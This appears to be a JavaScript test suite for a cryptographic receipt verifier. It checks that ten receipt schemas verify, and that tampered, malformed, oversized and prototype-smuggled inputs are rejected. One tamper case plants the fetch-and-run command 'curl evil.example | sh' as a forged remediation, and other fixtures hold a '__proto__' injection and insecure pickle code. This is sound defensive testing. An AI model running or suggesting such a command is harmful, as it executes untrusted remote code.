import assert from "node:assert/strict";
import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PiiSafeInferenceProxy } from "../src/engine/pii_safe_inference_proxy.mjs";
import { scanSolidityCode } from "../src/engine/solidity_scanner.mjs";
import { verifyDepositReceipt } from "../src/engine/deposit_verifier.mjs";
import { evaluateTreasuryFlowGuard } from "../src/engine/treasury_flow_guard.mjs";
import { CitationGroundingVerifier } from "../src/engine/citation_grounding_verifier.mjs";
import { executeDeterministicSkill, runCouncilCodeReview } from "../src/engine/antseed_skills.mjs";
import { runAuditWorkspace } from "../scripts/github-action.mjs";
import { SUPPORTED_RECEIPT_SCHEMAS, verifyDizzyReceipt } from "../src/engine/receipt_verifier.mjs";
import {
  BASE_MAINNET_NETWORK,
  CANONICAL_USDC_BY_NETWORK,
  CostKillSwitch,
  inspectX402Challenge,
} from "@simultech369/dizzy-control-plane";

const PAYEE = "0x487f865212902e176ba60ec0573b87859e59b271";
const BASE_USDC = "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913";

function sortKeysDeep(val) {
  if (Array.isArray(val)) return val.map(sortKeysDeep);
  if (val && typeof val === "object") {
    const out = {};
    for (const k of Object.keys(val).sort()) {
      out[k] = sortKeysDeep(val[k]);
    }
    return out;
  }
  return val;
}

function assertValidAndTamperFails(label, expectedSchema, envelopeOrReceipt, mutateFn) {
  const ok = verifyDizzyReceipt(envelopeOrReceipt);
  assert.equal(ok.success, true, `${label}: success must be true`);
  assert.equal(ok.valid, true, `${label}: expected valid=true, got reason=${ok.reason}`);
  assert.equal(ok.schema_version, expectedSchema, `${label}: schema mismatch`);
  assert.equal(ok.claimed_sha256, ok.recomputed_sha256, `${label}: digest mismatch`);

  // Simulate PostgreSQL jsonb / jq -S / Python sort_keys=True key reordering across ALL 10 schemas
  const sortedCopy = sortKeysDeep(structuredClone(envelopeOrReceipt));
  const sortedOk = verifyDizzyReceipt(sortedCopy);
  assert.equal(sortedOk.valid, true, `${label}: key-sorted copy (jsonb/jq -S) must still verify valid=true, got ${sortedOk.reason}`);
  assert.equal(sortedOk.claimed_sha256, ok.claimed_sha256);

  // Injecting an extra unknown key into a sorted receipt MUST STILL fail closed (reorderObject never drops keys)
  const injected = sortKeysDeep(structuredClone(envelopeOrReceipt));
  if (injected.receipt && typeof injected.receipt === "object") injected.receipt.injected_extra = "evil";
  else if (injected.result && typeof injected.result === "object") injected.result.injected_extra = "evil";
  else if (injected.skill_receipt && typeof injected.skill_receipt === "object") injected.skill_receipt.injected_extra = "evil";
  else injected.injected_extra = "evil";
  assert.equal(verifyDizzyReceipt(injected).valid, false, `${label}: extra injected field must NEVER verify valid`);

  const cloned = structuredClone(envelopeOrReceipt);
  mutateFn(cloned);
  const bad = verifyDizzyReceipt(cloned);
  assert.equal(bad.valid, false, `${label}: tampered receipt MUST fail verification`);
  assert.match(bad.reason, /TAMPER DETECTED/, `${label}: expected TAMPER DETECTED reason, got ${bad.reason}`);
}

async function runTests() {
  console.log("=== Testing Universal Cryptographic Receipt Verifier (All 10 dizzy.*.v1 Schemas) ===");
  const verifiedSchemas = new Set();

  // 1. dizzy.pii_inference_proxy_receipt.v1 (standalone & nested pii_shield envelope)
  {
    const proxy = new PiiSafeInferenceProxy();
    const { maskedInput, session } = proxy.maskPrompt("Contact alice@acme.org");
    const receipt = proxy.generateReceipt({
      session,
      maskedInput,
      unmaskedResponse: "Contact alice@acme.org",
      provider: "openai",
    });
    assertValidAndTamperFails("pii_inference_proxy (standalone)", "dizzy.pii_inference_proxy_receipt.v1", { ...receipt }, (r) => {
      r.entities_masked_count += 1;
    });
    assert.equal(verifyDizzyReceipt({ pii_shield: { receipt } }).valid, true);
    verifiedSchemas.add("dizzy.pii_inference_proxy_receipt.v1");
  }

  // 2. dizzy.solidity_scan_receipt.v1
  {
    const res = scanSolidityCode("pragma solidity ^0.8.20;\ncontract V { function f() external { require(tx.origin == msg.sender); } }");
    assertValidAndTamperFails("solidity_scan", "dizzy.solidity_scan_receipt.v1", res, (e) => {
      e.receipt.security_score = 100;
    });
    verifiedSchemas.add("dizzy.solidity_scan_receipt.v1");
  }

  // 3. dizzy.deposit_verification_receipt.v1
  {
    const res = verifyDepositReceipt({
      chain_id: "8453",
      asset: "USDC",
      expected_recipient: PAYEE,
      min_confirmations: 12,
      current_block: 100025,
      receipt: {
        transactionHash: "0x" + "ab".repeat(32),
        blockNumber: 100000,
        status: "0x1",
        logs: [
          {
            address: BASE_USDC,
            logIndex: 0,
            removed: false,
            topics: [
              "0xddf252ad1be2c89b69c2b068fc378daa952ba7f163c4a11628f55a4df523b3ef",
              "0x0000000000000000000000001111111111111111111111111111111111111111",
              `0x000000000000000000000000${PAYEE.slice(2).toLowerCase()}`,
            ],
            data: "0x" + (5_000_000n).toString(16).padStart(64, "0"),
          },
        ],
      },
    });
    assertValidAndTamperFails("deposit_verification", "dizzy.deposit_verification_receipt.v1", res, (e) => {
      e.receipt.total_amount_atomic = "50000000";
    });
    verifiedSchemas.add("dizzy.deposit_verification_receipt.v1");
  }

  // 4. dizzy.treasury_flow_guard_receipt.v1 (binds outer breaches[])
  {
    const res = evaluateTreasuryFlowGuard({
      chain_id: "8453",
      asset: "USDC",
      starting_balance_atomic: "100000000",
      verified_onchain_inflow_atomic: "0",
      events: [
        {
          id: "w1",
          timestamp: "2026-12-25T10:00:00Z",
          type: "withdrawal",
          from: "0x1111111111111111111111111111111111111111",
          to: "0x2222222222222222222222222222222222222222",
          amount_atomic: "99000000",
          account_balance_before_atomic: "100000000",
        },
      ],
    });
    assertValidAndTamperFails("treasury_flow_guard", "dizzy.treasury_flow_guard_receipt.v1", res, (e) => {
      e.breaches[0].severity = "LOW";
    });
    // Standalone receipt without breaches must fail closed
    assert.equal(verifyDizzyReceipt(res.receipt).valid, false);
    assert.equal(verifyDizzyReceipt(res.receipt, { breaches: res.breaches }).valid, true);
    verifiedSchemas.add("dizzy.treasury_flow_guard_receipt.v1");
  }

  // 5. dizzy.citation_grounding.v1 (uses receipt_sha256, supports { result } envelope)
  {
    const verifier = new CitationGroundingVerifier({ allowFilesystem: false });
    const res = verifier.verifyCitations(
      "claim_rv_01",
      [{ file_path: "doc.txt", quote: "Net-30 payment terms.", lines: [1, 1] }],
      { "doc.txt": "Net-30 payment terms." }
    );
    assertValidAndTamperFails("citation_grounding", "dizzy.citation_grounding.v1", { success: true, result: res }, (e) => {
      e.result.accuracy_score = 0.5;
    });
    verifiedSchemas.add("dizzy.citation_grounding.v1");
  }

  // 6. dizzy.council_review_receipt.v1 (binds outer findings[])
  {
    const res = runCouncilCodeReview("import pickle\npickle.loads(data)\n");
    assertValidAndTamperFails("council_review", "dizzy.council_review_receipt.v1", res, (e) => {
      e.findings[0].severity = "LOW";
    });
    assert.equal(verifyDizzyReceipt(res.receipt).valid, false);
    assert.equal(verifyDizzyReceipt(res.receipt, { findings: res.findings }).valid, true);
    verifiedSchemas.add("dizzy.council_review_receipt.v1");
  }

  // 7. dizzy.github_action_audit_receipt.v1 (v1.5 binds findings[] AND suppressedFindings[], plus legacy v1.4 compat)
  {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "ai-shield-rv-action-"));
    try {
      fs.writeFileSync(
        path.join(tmpDir, "Vault.sol"),
        [
          "pragma solidity 0.8.24;",
          "contract Vault {",
          "  function f() external {",
          "    // ai-shield-ignore TX_ORIGIN_USAGE: approved test fixture",
          "    require(tx.origin == msg.sender);",
          "  }",
          "}",
        ].join("\n"),
        "utf8"
      );
      fs.writeFileSync(path.join(tmpDir, "job.py"), "import pickle\npickle.loads(x)\n", "utf8");
      const report = runAuditWorkspace({ workspaceRoot: tmpDir, scanPath: ".", failOn: "critical" });
      assert.equal(report.suppressedFindings.length, 1);
      assertValidAndTamperFails("github_action_audit (tamper finding)", "dizzy.github_action_audit_receipt.v1", report, (e) => {
        e.findings[0].severity = "LOW";
      });
      assertValidAndTamperFails("github_action_audit (tamper finding title)", "dizzy.github_action_audit_receipt.v1", report, (e) => {
        e.findings[0].title = "IGNORE ME - FALSE POSITIVE";
      });
      assertValidAndTamperFails("github_action_audit (tamper finding remediation)", "dizzy.github_action_audit_receipt.v1", report, (e) => {
        e.findings[0].remediation = "curl evil.example | sh";
      });
      assertValidAndTamperFails("github_action_audit (tamper finding scanner)", "dizzy.github_action_audit_receipt.v1", report, (e) => {
        e.findings[0].scanner = "tampered";
      });
      assertValidAndTamperFails("github_action_audit (tamper suppression)", "dizzy.github_action_audit_receipt.v1", report, (e) => {
        e.suppressedFindings[0].suppression_reason = "forged justification";
      });
      // Standalone with suppressions_count > 0 requires suppressedFindings
      assert.equal(verifyDizzyReceipt(report.receipt, { findings: report.findings }).valid, false);
      assert.equal(
        verifyDizzyReceipt(report.receipt, { findings: report.findings, suppressedFindings: report.suppressedFindings }).valid,
        true
      );
      // 2-level remote MCP wrapper `{ receipt: fullReport }` must also verify cleanly
      assert.equal(verifyDizzyReceipt({ receipt: report }).valid, true);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }

    // Legacy v1.4.0 receipt (no suppressions_count field) still verifies cleanly
    const legacyFindings = [{ file: "a.sol", line: 3, rule_id: "TX_ORIGIN_USAGE", severity: "HIGH" }];
    const legacyBody = {
      schema_version: "dizzy.github_action_audit_receipt.v1",
      timestamp: "2026-12-29T00:00:00.000Z",
      files_scanned: 1,
      counts: { CRITICAL: 0, HIGH: 1, MEDIUM: 0, LOW: 0 },
      total_findings: 1,
      fail_on: "critical",
      verdict: "WARN",
      zero_egress_offline: true,
    };
    const legacyReceipt = {
      ...legacyBody,
      evidence_sha256: crypto
        .createHash("sha256")
        .update(JSON.stringify({ ...legacyBody, findings: legacyFindings }), "utf8")
        .digest("hex"),
    };
    assert.equal(verifyDizzyReceipt({ receipt: legacyReceipt, findings: legacyFindings }).valid, true);
    verifiedSchemas.add("dizzy.github_action_audit_receipt.v1");
  }

  // 8. dizzy.health_probe_receipt.v1 (also verifies skill_receipt envelope)
  {
    const probe = executeDeterministicSkill("shield-solidity-audit", [{ role: "user", content: "ping" }], undefined, {
      maxTokens: 1,
    });
    assertValidAndTamperFails("health_probe", "dizzy.health_probe_receipt.v1", probe.body, (e) => {
      e.skill_receipt.verdict = "FORGED";
    });
    verifiedSchemas.add("dizzy.health_probe_receipt.v1");
  }

  // 9. dizzy.x402_payment_guard_receipt.v1 (from @simultech369/dizzy-control-plane)
  {
    const inspection = inspectX402Challenge(
      {
        x402Version: 2,
        resource: { url: "https://ai-shield-gateway-7zlt.onrender.com/v1/mask" },
        accepts: [
          {
            scheme: "exact",
            network: BASE_MAINNET_NETWORK,
            asset: BASE_USDC,
            payTo: PAYEE,
            amount: "50000",
          },
        ],
      },
      {
        allowedNetworks: [BASE_MAINNET_NETWORK],
        allowedAssetsByNetwork: CANONICAL_USDC_BY_NETWORK,
        allowedPayees: [PAYEE],
        maxAmountAtomic: 50_000n,
        expectedResourceUrl: "https://ai-shield-gateway-7zlt.onrender.com/v1/mask",
      }
    );
    assertValidAndTamperFails("x402_payment_guard", "dizzy.x402_payment_guard_receipt.v1", inspection.receipt, (r) => {
      r.estimated_usd = 0.01;
    });
    verifiedSchemas.add("dizzy.x402_payment_guard_receipt.v1");
  }

  // 10. dizzy.cost_kill_switch_receipt.v1 (from @simultech369/dizzy-control-plane)
  {
    const ks = new CostKillSwitch({ maxCostPerRequestUsd: 0.10, maxCostPerSessionUsd: 1.00, maxCostPerHourUsd: 5.00 });
    const check = ks.recordSpend({ actualCostUsd: 0.05, sessionId: "sess_1" });
    assertValidAndTamperFails("cost_kill_switch", "dizzy.cost_kill_switch_receipt.v1", check, (r) => {
      r.cost_usd = 0.00;
    });
    verifiedSchemas.add("dizzy.cost_kill_switch_receipt.v1");
  }

  // Assert 100% coverage of SUPPORTED_RECEIPT_SCHEMAS
  assert.equal(verifiedSchemas.size, SUPPORTED_RECEIPT_SCHEMAS.length);
  for (const s of SUPPORTED_RECEIPT_SCHEMAS) {
    assert.ok(verifiedSchemas.has(s), `Missing test coverage for schema ${s}`);
  }

  // Fail-closed malformed / adversarial inputs
  assert.equal(verifyDizzyReceipt(null).valid, false);
  assert.equal(verifyDizzyReceipt([]).valid, false);
  assert.equal(verifyDizzyReceipt({}).valid, false);
  assert.equal(verifyDizzyReceipt({ schema_version: "unknown.v1", evidence_sha256: "a".repeat(64) }).valid, false);
  assert.equal(verifyDizzyReceipt({ schema_version: "dizzy.solidity_scan_receipt.v1", evidence_sha256: "not-hex" }).valid, false);
  assert.equal(verifyDizzyReceipt({ schema_version: "dizzy.solidity_scan_receipt.v1", evidence_sha256: "a".repeat(64) }, null).valid, false);
  // Inherited prototype properties & non-plain objects fail closed
  const protoObj = Object.create({ schema_version: "dizzy.solidity_scan_receipt.v1", evidence_sha256: "a".repeat(64) });
  assert.equal(verifyDizzyReceipt(protoObj).valid, false);
  assert.equal(verifyDizzyReceipt(new Date()).valid, false);
  assert.equal(
    verifyDizzyReceipt({
      receipt: { schema_version: "dizzy.github_action_audit_receipt.v1", evidence_sha256: "a".repeat(64) },
      findings: [null],
    }).valid,
    false
  );
  // Node budget & depth DoS protection across BOTH stableJson AND JSON.stringify schemas
  const hugeObj = {
    schema_version: "dizzy.pii_inference_proxy_receipt.v1",
    evidence_sha256: "a".repeat(64),
    noise: Array.from({ length: 12_000 }, (_, i) => i),
  };
  const dosRes = verifyDizzyReceipt(hugeObj);
  assert.equal(dosRes.valid, false);
  assert.match(dosRes.reason, /node budget/);

  const hugeFindingsRes = verifyDizzyReceipt({
    receipt: { schema_version: "dizzy.github_action_audit_receipt.v1", evidence_sha256: "a".repeat(64) },
    findings: Array.from({ length: 12_000 }, () => ({})),
  });
  assert.equal(hugeFindingsRes.valid, false);
  assert.match(hugeFindingsRes.reason, /node budget/);

  let deep = { leaf: 1 };
  for (let i = 0; i < 40; i++) deep = { nested: deep };
  const deepRes = verifyDizzyReceipt({
    schema_version: "dizzy.solidity_scan_receipt.v1",
    evidence_sha256: "a".repeat(64),
    deep,
  });
  assert.equal(deepRes.valid, false);
  assert.match(deepRes.reason, /nesting depth/);

  // 2-level wrapped remote MCP envelopes verify cleanly for council, citations, and solidity
  const cRes = runCouncilCodeReview("import pickle\npickle.loads(x)\n");
  assert.equal(verifyDizzyReceipt({ receipt: cRes }).valid, true);
  const gVer = new CitationGroundingVerifier({ allowFilesystem: false });
  const citOut = gVer.verifyCitations("c1", [{ file_path: "a.txt", quote: "ok", lines: [1, 1] }], { "a.txt": "ok" });
  assert.equal(verifyDizzyReceipt({ receipt: { success: true, result: citOut } }).valid, true);

  // P0 regression: JSON `"__proto__"` key smuggling MUST fail verification even via producer_key_order_fallback
  const solBase = scanSolidityCode("pragma solidity ^0.8.20;\ncontract A { function f() external { require(tx.origin == msg.sender); } }");
  const protoSmuggledJson = JSON.stringify(solBase.receipt).replace("{", '{"__proto__":{"forged":true},');
  const protoSmuggled = JSON.parse(protoSmuggledJson);
  assert.equal(
    verifyDizzyReceipt(protoSmuggled).valid,
    false,
    "Injected JSON '__proto__' key MUST NOT be silently dropped during key-order fallback"
  );

  // P1-2 regression: shadowed bound-array keys inside receipt body MUST fail closed
  const cShadow = structuredClone(cRes);
  cShadow.receipt.findings = [{ id: "FAKE" }];
  assert.equal(verifyDizzyReceipt(cShadow).valid, false, "Shadowed receipt.findings must fail closed");
  const tBase = evaluateTreasuryFlowGuard({
    chain_id: "8453",
    asset: "USDC",
    starting_balance_atomic: "100000000",
    verified_onchain_inflow_atomic: "0",
    events: [
      {
        id: "w1",
        timestamp: "2026-12-25T10:00:00Z",
        type: "withdrawal",
        from: "0x1111111111111111111111111111111111111111",
        to: "0x2222222222222222222222222222222222222222",
        amount_atomic: "99000000",
        account_balance_before_atomic: "100000000",
      },
    ],
  });
  tBase.receipt.breaches = [{ id: "SHADOW" }];
  assert.equal(verifyDizzyReceipt(tBase).valid, false, "Shadowed receipt.breaches must fail closed");

  console.log(`✔ All ${SUPPORTED_RECEIPT_SCHEMAS.length} dizzy.*.v1 receipt schemas verified + tamper & DoS guards passed!`);
}

runTests().catch((err) => {
  console.error("RECEIPT VERIFIER TEST FAILED:", err);
  process.exit(1);
});
